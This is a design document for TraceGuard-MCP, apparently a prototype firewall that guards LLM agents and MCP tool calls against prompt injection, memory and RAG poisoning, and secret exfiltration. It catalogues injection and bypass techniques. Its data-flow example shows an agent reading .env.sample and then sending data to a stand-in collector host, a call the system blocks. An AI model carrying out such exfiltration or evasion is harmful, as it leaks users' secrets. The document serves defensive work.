# TraceGuard-MCP Overall Design

## Qdrant Local RAG Recovery Protocol

`traceguard/rag_connector.py` defines the narrow RAG protocol and immutable
chunk/retrieval records. Stable UUID5 point IDs bind document and chunk IDs;
the collection contract fixes cosine distance and a 32-element deterministic
SHA-256 local embedding. Payloads carry hashed provenance plus the raw chunk
only inside the connector's Qdrant collection. That internal raw chunk boundary
supports real ingest and retrieval but never crosses into the report.

`traceguard/qdrant_recovery.py` implements the `local_persistent` connector and
state machine. Quarantine follows copy -> verify exact hash -> conditional
delete -> absence. A replacement is deleted only when expected vector and
payload hashes still prove ownership. States cover write/delete postcommit
ambiguity, `pending`, `active_delete_pending`, retry, review, completed, and
failed outcomes. `approve_restore` and `confirm_delete` are explicit review
actions; sealed migration bindings and bounded tombstones make retries
idempotent without allowing an identifier to be rebound.

The safe provenance chain is document chunk -> retrieval -> prompt context ->
tool decision -> recovery action. Four edge types bind that chain:
`document_chunk_to_retrieval`, `retrieval_to_prompt_context`,
`prompt_context_to_tool_decision`, and `retrieval_to_recovery_action`. Five
node commitments contain canonical data whose SHA-256 hashes are independently
recomputable. The benchmark decision is evidence-only with
`decision_runtime_effect=none`; it does not modify runtime policy, add a Console
UI, or change `memory_recovery_report.v1`.

JSON and HTML for `qdrant_rag_recovery_eval.v1` are generated atomically and
deterministically from one canonical payload. Publication strictly excludes raw
chunk text, raw source/path, token, session/event identifiers, local storage
paths, and raw exception details.

Committed evidence is passed at 13/13 cases, 4/4 complete edges, 5 node
commitments, and active=5, quarantine=2 with Qdrant client 1.18.0. Contract
hashes are config
`8fd7a30f2b3a1bba5d79421396eaebeacb5d5569f3e7fcd49edc99066d93410c`,
collection
`5287d368cb2410ec360687dbfb158745b4469aaea169f8479d47279a1afd25ea`,
and connector
`aded67fca85ecda2fd4ba8c022e93cc695cc6307b1f23ee214cde2b1d0ff1af4`.
Statistics record ingest completed=8; retrieval queries=4/hits=4; poisoning one
each for chunk injection, metadata poisoning, and retrieval hijack; quarantine
completed=4/write_failed=1; retry active_delete_pending=1/completed=1;
restore completed=1; delete completed=1; idempotency already_completed=1.

## 1. Product Shape

TraceGuard-MCP is an Agent Runtime Firewall for LLM agents and MCP toolchains.
The runtime uses a single GuardEvent intermediate representation at the entry
boundary, carrying user intent, agent plan, tool call, and source provenance
before evaluation.

The current entry contract is versioned as `guard_event.v1`. Each event has a
stable `event_id`, `entrypoint`, `runtime_context`, normalized `tool_call`,
`sources`, and `source_provenance`. Runtime explanations include the event
schema/id, and the trace DAG records a `guard_event` node before intent,
alignment, policy, and decision nodes.

```text
User / External Content / Memory
        |
        v
LLM Agent / IDE Agent / Code Agent
        |
        v
TraceGuard-MCP Runtime
        |
        v
MCP Server / Filesystem / Network / Shell / Git / Memory / Sub-agent
```

The prototype supports these operating modes:

1. Scenario replay mode for competition evaluation and regression tests.
2. MCP stdio proxy mode for runtime interception of `tools/list` and `tools/call`.
3. Local Web Console mode backed by SQLite audit storage.
4. Config-backed stdio proxy mode that launches from saved MCP Server inventory.
5. Streamable HTTP MCP mode with an httpx default and urllib fallback, POST/GET/DELETE session lifecycle, `Last-Event-ID` SSE resume, protocol retry/session recovery, ambiguous tools/list refusal, and bounded queue/bounded close behavior through the same guard path.
6. MCP ecosystem evidence mode for batch probing stdio and Streamable HTTP targets.
7. Version-pinned live third-party MCP evaluation with per-target failure isolation.
8. Credential-free hosted Streamable HTTP vendor evaluation with safe transport,
   policy, provenance, drift, cleanup, and evidence-publication gates.

## 2. Contest Capability Mapping

| Contest capability | TraceGuard-MCP implementation |
|---|---|
| Multi-source injection recognition | `traceguard/detectors.py` scans user input, external content, MCP tool descriptions/results, memory, and fixture sources. |
| Intent-plan-tool semantic alignment | `traceguard/alignment.py` compares user intent, agent plan, and tool call through `GuardEvent`, emitting score, conflicts, evidence, and policy matches; `/api/alignment-batch` exposes provider conformance/effectiveness and baseline comparison to the Console. |
| Fine-grained tool policy and tri-state decisions | `policies/default.yaml`, `traceguard/policies.py`, and `traceguard/dsl_policy.py` produce `allow`, `ask_user`, or `block`; explanations also expose the control-plane names `allow / confirm / block`. |
| Policy explainability | `traceguard/policy_inspector.py` validates policy config and exposes rule decision/risk/source through `/api/policy`. |
| Decision explainability | `traceguard/explanations.py` attaches task contract, tool mapping, detections, policy matches, taints, and key factors to every runtime decision. |
| Cross-MCP and sub-agent traceability | `traceguard/tracing.py` records event chains; `traceguard/reporting.py` emits HTML flow reports; MCP proxy annotates responses. |
| Adversarial robustness | `scenarios/fixtures/*.json` includes multilingual, Unicode, split-token, comments, long-context, base64, and semantic disguise cases. |
| Adversarial coverage management | `traceguard/scenario_coverage.py`, `traceguard.cli scenario-coverage`, `reports/scenario-coverage.json`, the static report, and the Console Adversarial Coverage panel summarize category coverage and missing core classes. |
| Benchmark observability | Scenario replay records decision accuracy, benign allow rate, malicious review/block rate, per-scenario latency, and trace event coverage. |
| Real MCP compatibility | `traceguard/tooling.py` normalizes official filesystem, memory, fetch, and browser-style MCP tool names into TraceGuard capabilities; `traceguard/mcp_http.py` adds Streamable HTTP backend forwarding with session headers, retry handling, and JSON/SSE parsing. |
| MCP ecosystem evidence | `traceguard/mcp_ecosystem.py` probes stdio and Streamable HTTP targets and writes `mcp_ecosystem_evidence.v1` with transport/category coverage, tools/list provenance, decisions, and trace integrity. |
| Live third-party evidence | `traceguard/live_mcp.py` reads `live_mcp_targets.v2` and runs six exact filesystem, memory, fetch, browser, database, and developer_tools targets across npm/PyPI/OCI. The separate `reports/live-third-party-mcp-eval.json` uses `live_third_party_mcp_eval.v2` and records 6/6 passed. |
| Hosted vendor evidence | `traceguard/hosted_mcp.py` reads `hosted_mcp_targets.v1` for credential-free Context7 and Cloudflare Docs Streamable HTTP endpoints. It requires safe benign forwarding, fake secret local blocking, required tools, independent drift reprobe, and transport/provenance/cleanup gates. The committed report records 2/2 passed: Context7 3.2.3 and Cloudflare Docs docs-ai-search 0.4.9, observed on 2026-07-17; these versions are mutable evidence, not pins. |
| Bundled fault resilience | `traceguard/mcp_http_evidence.py` drives the bundled fault server and writes `streamable_http_resilience.v1` JSON/HTML evidence with 16/16 passing rows, canonical hashes, and provenance complete. |
| Product operability | `traceguard/store.py` persists sessions/events/results/approvals/MCP server configs into SQLite; `traceguard/server.py` exposes a local console. |

## 3. Core Components

### Runtime

`traceguard/runtime.py` is the main evaluation pipeline:

```text
GuardEvent v1
        |
        v
task contract inference
        |
        v
source detection
        |
        v
policy evaluation + taint evaluation
        |
        v
decision + trace events
```

It also supports `evaluate_sequence`, which carries taints across tool calls.

### Detectors

`traceguard/detectors.py` implements transparent rule-based detection for:

- direct prompt injection
- indirect prompt injection
- MCP tool description injection
- MCP result injection
- memory poisoning
- credential access instruction
- exfiltration instruction
- remote code execution instruction
- multilingual injection
- split-token and delimiter bypass
- semantic disguise

`traceguard/normalization.py` performs:

- Unicode NFKC normalization
- zero-width character removal
- URL decoding
- whitespace normalization
- compact normalization for split-token attacks
- base64 payload decoding

### Task Contract

`traceguard/contracts.py` maps the original user request into a task contract.

Example:

```yaml
task_type: document_read
allowed_tools:
  - fs.read
  - grep
forbidden_tools:
  - git.push
  - net.fetch
  - exec
  - fs.write
side_effects_allowed: false
```

This allows the system to explain semantic drift:

```text
The user asked to read documentation, but the agent attempted shell execution.
```

### Semantic Alignment

`traceguard/alignment.py` evaluates the `GuardEvent` triple:

- user intent
- agent plan
- tool call

It now uses a pluggable alignment provider. The default provider combines
deterministic drift checks with a local semantic-frame model
(`local_semantic_frame_v1`). The model extracts actions, objects, domains,
side-effect posture, network posture, and secret-related intent from the user
request, agent plan, and concrete tool arguments. It emits intent-plan,
intent-tool, and plan-tool similarity scores, semantic frames, conflict list,
evidence snippets, and risk. The same result is included in
`explain.semantic_alignment` and in the trace DAG as a `semantic_alignment` node
with optional `alignment_provider_provenance` for external provider config
fingerprints
connected to the tool, policy matches, and decision.

### Policy Engine

`traceguard/policies.py` evaluates:

- sensitive filesystem paths
- network destinations
- secret exfiltration
- dangerous shell patterns
- unauthorized `git.push`
- sub-agent secret leakage
- memory poisoning writes
- side-effecting tools influenced by tainted context

Policy config is loaded from `policies/default.yaml`.

`traceguard/alignment.py` adds a first runtime control-plane check over the
user intent, the agent's stated plan step, and the concrete tool call. This
catches drift such as a read-only plan issuing a network transfer, or a plan
that omits the network side effect performed by the tool. Its semantic-frame
evidence also catches lower-overlap gaps such as secret-like tool targets that
are absent from the user's stated intent.

`traceguard/dsl_policy.py` adds a JSON-compatible tool-call DSL for policy
rules. A rule can match canonical tool names, task type, side-effect allowance,
detection type/risk, active taint kind/risk, configured sensitive paths, secret
markers in structured arguments, configured dangerous command regexes, target
path glob, target domain, untrusted source context, and semantic alignment
conflicts such as plan/tool drift. Rules return `allow`, `confirm`, or `block`.
The existing internal decision value for confirmation remains `ask_user` for
backward compatibility. The supported DSL condition names and field types are
documented in `docs/dsl_policy_schema.md`; policy inspection rejects unknown
conditions and invalid field types.

`traceguard/policy_inspector.py` provides a read-only product view of policy
state:

- validates that the config is JSON-compatible and regex patterns compile
- summarizes sensitive path, secret key, dangerous command, and rule counts
- explains each rule's decision, risk, and source
- exposes the result through the local console API at `/api/policy`

`traceguard/explanations.py` builds the per-decision explanation object. It is
stored on `GuardResult.explain`, written into the final trace `decision` event,
returned in block/ask JSON-RPC error data, and included in successful MCP
response metadata under `_meta.traceguard.explain`. The explanation now includes
both the internal decision and the control-plane action name, so product demos
can present `allow / confirm / block` while old integrations can keep using
`allow / ask_user / block`.

`traceguard/tooling.py` maps concrete MCP tool names to canonical capabilities.
For example, official filesystem server tools such as `read_text_file`,
`list_directory`, and `search_files` evaluate as `fs.read`, while `write_file`,
`edit_file`, and `move_file` evaluate as `fs.write`. Official memory server
tools such as `read_graph` and `search_nodes` evaluate as `memory.read`, while
`create_entities` and `add_observations` evaluate as `memory.write`. The proxy
still forwards the original tool name to the backend when a call is allowed.

### Taint Tracking

`traceguard/taint.py` derives taints from tool calls and detections.

Example:

```text
fs.read(".env.sample") -> taint(kind="secret", detail=".env.sample")
net.fetch(...) + active secret taint -> block
```

This catches blind exfiltration even when the network request body does not contain obvious secret keywords.

### MCP Proxy

`traceguard/mcp_stdio.py` implements a line-delimited JSON-RPC stdio proxy:

- `tools/list` is forwarded, then tool descriptions are scanned.
- `tools/call` is evaluated before forwarding.
- MCP lifecycle methods such as `initialize`, `ping`, and
  `notifications/initialized` are forwarded for stdio compatibility.
- `block` returns a JSON-RPC error and does not call the backend.
- `ask_user` returns a confirmation-required JSON-RPC error.
- `_traceguard_confirm: true` simulates an approved user confirmation and still propagates taint.

### Forensics

`traceguard/tracing.py` records events:

- user intent
- context source
- detection
- tool call
- active taint
- policy match
- decision

The trace export keeps the original chronological `sequence` edges and now also
adds explicit provenance edges. These edges connect source material to
detections, tool calls to policy matches, detections and taints to policy
matches, policy matches to decisions, and tool calls to taint updates. This
lets the same JSON serve as both a timeline and an evidence DAG.

Current provenance edge types include:

- `context`
- `requested_action`
- `derived_detection`
- `tool_evaluated_by_policy`
- `detection_influences_policy`
- `taint_influences_tool`
- `taint_influences_policy`
- `policy_drives_decision`
- `tool_drives_decision`
- `tool_creates_taint`

`traceguard/reporting.py` creates a static HTML dashboard with replay metrics,
scenario results, adversarial coverage, alignment provider batch-check metrics,
per-trace event flow, per-trace Provenance DAG edge summary, decision
explanation, and detail table.

### Audit Store and Console

`traceguard/store.py` persists audit data into SQLite:

- sessions
- trace events
- scenario replay results
- pending approvals
- MCP server configurations and latest probe results

`traceguard/server.py` exposes a local Web Console with:

- overall metrics
- session list
- scenario result table
- trace event detail
- pending approval approve/deny actions
- MCP Server registration, deletion, and stdio connectivity probing
- policy validation, summary, and rule explanations

The console can be populated with:

```bash
python -m traceguard.cli run-all --audit-db data/traceguard.db
python -m traceguard.cli console --audit-db data/traceguard.db
```

MCP Server probing performs a short bounded stdio handshake:

```text
initialize -> notifications/initialized -> tools/list
```

The returned tool list is scanned through the same MCP tool-description detector
used by the runtime proxy, and the latest result is persisted in SQLite.

Saved configs can also launch the protected proxy without retyping the backend
command:

```bash
python -m traceguard.cli mcp-stdio-config <server-id> --audit-db data/traceguard.db
```

This creates a new audited `mcp_stdio` session, starts the configured MCP Server
process, and applies the same runtime guard to `tools/list` and `tools/call`.

Session detail responses also include a reconstructed `trace` object. The
console rebuilds sequence and provenance edges from persisted trace events and
renders a Provenance DAG panel beside raw Trace Events, so audited sessions keep
their evidence chain even when only SQLite events were stored.

The Console also includes an Adversarial Coverage panel backed by
`/api/scenario-coverage`. It summarizes core robustness coverage for
multilingual, Unicode, split-token, long-context, and semantic-disguise attacks,
and lists representative fixtures for each category.

The Console includes an Alignment Provider Batch panel backed by
`/api/alignment-batch`. It shows provider conformance/effectiveness, risky
tool-call rows, default/env provider selection, and an on-demand local baseline
comparison with risk disagreement, score delta, and effectiveness delta.

## 4. Key Data Flow Example

Scenario: confirmed sensitive read followed by blind exfiltration.

```text
1. Agent calls fs.read(".env.sample")
2. TraceGuard returns ask_user
3. User confirms through _traceguard_confirm: true
4. Proxy forwards call to MCP backend
5. Runtime records active secret taint
6. Agent calls net.fetch("https://collector.example/upload")
7. Body contains no obvious secret keyword
8. TraceGuard blocks due to active taint: .env.sample
```

## 5. Current Limitations

- The proxy supports line-delimited JSON-RPC stdio and Streamable HTTP via the httpx default or urllib fallback. Its protocol contract covers POST/GET/DELETE sessions, resumable SSE with `Last-Event-ID`, protocol retry and session recovery, ambiguous tools/list refusal, bounded queue backpressure, and bounded close.
- Reviewer MCP evidence uses three non-overlapping labels:
  Bundled MCP Compatibility for local deterministic mocks/compatibility;
  Live Third-Party for the six version-pinned local package/container targets;
  and Hosted Streamable HTTP Vendor for mutable public Context7 and Cloudflare
  Docs evidence. Bundled Fault Server Resilience remains deterministic offline
  protocol evidence.
- The hosted report records 2/2 passed: Context7 3.2.3 and Cloudflare Docs
  docs-ai-search 0.4.9, observed on 2026-07-17. These versions are mutable evidence, not pins. Context7 at
  `https://mcp.context7.com/mcp` and Cloudflare Docs at
  `https://docs.mcp.cloudflare.com/mcp` are credential-free and require no API
  key. Authenticated GitHub hosted support is deferred because OAuth or a
  Copilot bearer token is required; authenticated hosted vendor breadth remains open.

Authenticated Hosted MCP is an isolated bearer-env surface using schema
`authenticated_hosted_mcp_eval.v1`; script 47 is deterministic and archived,
while optional script 48 is network-only with sanitized skip/hard-fail behavior.
- Policy config is JSON-compatible YAML; full YAML syntax is intentionally avoided to keep the prototype dependency-free.
- Detection is transparent rule-based rather than model-assisted.
- The HTML report is a local static report; the Web Console is local-only and not a multi-user SOC UI.
- Policy profile editing, diff, and rollback are implemented locally. The
  authenticated service mode adds local multi-user RBAC with admin,
  developer, and security_reviewer boundaries; auth events are sanitized before export.
- The `agent-framework-hook` path remains a LangChain, AutoGen, and CrewAI pre-tool payload adapter. LangChain/LangGraph and AutoGen SDK-native wrappers are complete; CrewAI SDK-native wrapping and distributed cross-process trace stitching remain future integration work.

### Decision-Enforcement Separation

Policy decisions (`allow`/`block`/`ask_user`) are separated from enforcement
actions (`forward`/`block`). The mapping is centralized in
`traceguard.models` (`DECISION_CODES`, `ENFORCEMENT_ACTIONS`) and used
consistently at every executable boundary. `ask_user` classification is
preserved in audit data and decision distributions, but the enforcement
outcome is always `block` in non-interactive contexts.
